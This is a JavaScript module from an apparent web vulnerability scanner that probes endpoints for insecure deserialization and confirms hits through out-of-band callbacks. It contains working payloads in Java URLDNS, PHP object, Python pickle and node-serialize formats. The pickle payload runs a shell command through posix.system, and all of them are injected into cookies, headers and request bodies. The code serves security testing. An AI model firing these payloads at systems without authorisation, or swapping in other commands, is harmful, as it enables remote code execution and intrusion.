import axios from 'axios';
import { logger } from '../utils/logger.js';

/**
 * Serialized payloads that trigger Out-of-Band DNS/HTTP callbacks upon deserialization
 */
const PAYLOADS = {
    // Java native URLDNS gadget — standard JRE gadget that triggers DNS lookup on any JDK without dependencies
    javaUrlDns: (oastDomain) => {
        // Base64-encoded URLDNS gadget with target domain interpolated
        return Buffer.from(
            `\xac\xed\x00\x05sr\x00\x11java.util.HashMap\x05\x07\xda\xc1\xc3\x16` +
            `\x60\xd1\x03\x00\x02F\x00\nloadFactorI\x00\tthresholdxp?@\x00\x00\x00` +
            `\x00\x00\x0cw\x08\x00\x00\x00\x10\x00\x00\x00\x01sr\x00\x0cjava.net.URL` +
            `\x96%73\xd3\xcc\xa6\x03\x00\x07I\x00\x04portL\x00\tauthorityt\x00\x12Ljava/lang/String;` +
            `L\x00\x04fileq\x00~\x00\x01L\x00\x04hostq\x00~\x00\x01L\x00\x08protocolq\x00~\x00\x01` +
            `I\x00\x0chashCodeXp\xff\xff\xff\xfft\x00${String.fromCharCode(oastDomain.length)}${oastDomain}` +
            `t\x00\x00t\x00${String.fromCharCode(oastDomain.length)}${oastDomain}t\x00\x04httpp\x11px`,
            'binary'
        ).toString('base64');
    },
    
    // PHP (O:) - Object injection probe
    php: (oastDomain) => Buffer.from(`O:14:"SecoraCallback":1:{s:3:"cmd";s:${oastDomain.length + 9}:"ping -c 1 ${oastDomain}";}`).toString('base64'),
    
    // Python (pickle) - __reduce__ method targeting DNS ping
    python: (oastDomain) => Buffer.from(`cposix\nsystem\np0\n(S'ping -c 1 ${oastDomain}'\np1\ntp2\nRp3\n.`).toString('base64'),
    
    // Node.js (node-serialize) - IIFE targeting DNS resolution
    nodejs: (oastDomain) => Buffer.from(`{"rce":"_$$ND_FUNC$$_function(){require('dns').resolve('${oastDomain}', function(){});}()"}`).toString('base64')
};

export async function testDeserialization(endpoint, options = {}) {
    const findings = [];
    const timeout = options.timeout || 10000;
    
    if (!options.oastClient) {
        logger.debug(`[Deserialization] OAST client required for blind deserialization testing.`);
        return findings;
    }

    logger.info(`[Deserialization] Testing endpoint: ${endpoint.url}`);

    try {
        const oastDomain = options.oastClient.getDomain();

        // 1. HTTP Headers & Cookies
        const headerPayloads = {
            'Cookie': `session=${PAYLOADS.javaUrlDns(oastDomain)}`,
            'X-Serialized-State': PAYLOADS.php(oastDomain),
            'Authorization': `Bearer ${PAYLOADS.nodejs(oastDomain)}`
        };

        try {
            await axios.get(endpoint.url, {
                headers: { ...endpoint.headers, ...headerPayloads },
                timeout,
                validateStatus: () => true
            });
        } catch (e) {}

        // 2. POST Body Injections
        if (endpoint.method === 'POST' || endpoint.method === 'PUT') {
            const bodyPayloads = {
                java_obj: PAYLOADS.javaUrlDns(oastDomain),
                php_obj: PAYLOADS.php(oastDomain),
                py_obj: PAYLOADS.python(oastDomain),
                node_obj: PAYLOADS.nodejs(oastDomain)
            };

            const reqData = endpoint.data ? { ...endpoint.data, ...bodyPayloads } : bodyPayloads;

            try {
                await axios({
                    method: endpoint.method,
                    url: endpoint.url,
                    headers: { ...endpoint.headers, 'Content-Type': 'application/json' },
                    data: reqData,
                    timeout,
                    validateStatus: () => true
                });
            } catch (e) {}
        }

        // Wait for potential OAST interactions
        await new Promise(r => setTimeout(r, 4000));
        const interactions = await options.oastClient.getInteractions();

        if (interactions && interactions.length > 0) {
            findings.push({
                title: 'Insecure Deserialization Vulnerability',
                description: `The application deserializes untrusted user-controlled objects. An Out-of-Band interaction was received on our OAST listener, confirming that serialized objects are executed by the server runtime.`,
                category: 'INJECTION',
                severity: 'CRITICAL',
                cvss: 9.8,
                owasp: 'A08:2021',
                cwe: 'CWE-502',
                remediation: 'Avoid deserializing untrusted data. Use safe data interchange formats such as JSON or Protocol Buffers. If serialization is unavoidable, implement cryptographic signature verification (HMAC).',
                detectedBy: 'deserialization-engine',
                confidence: 100,
                evidence: [
                    { type: 'NETWORK', title: 'OAST Callback Proof', content: JSON.stringify(interactions[0], null, 2) }
                ]
            });
        }

    } catch (e) {
        logger.error(`[Deserialization] Test failed: ${e.message}`);
    }

    return findings;
}

export default testDeserialization;
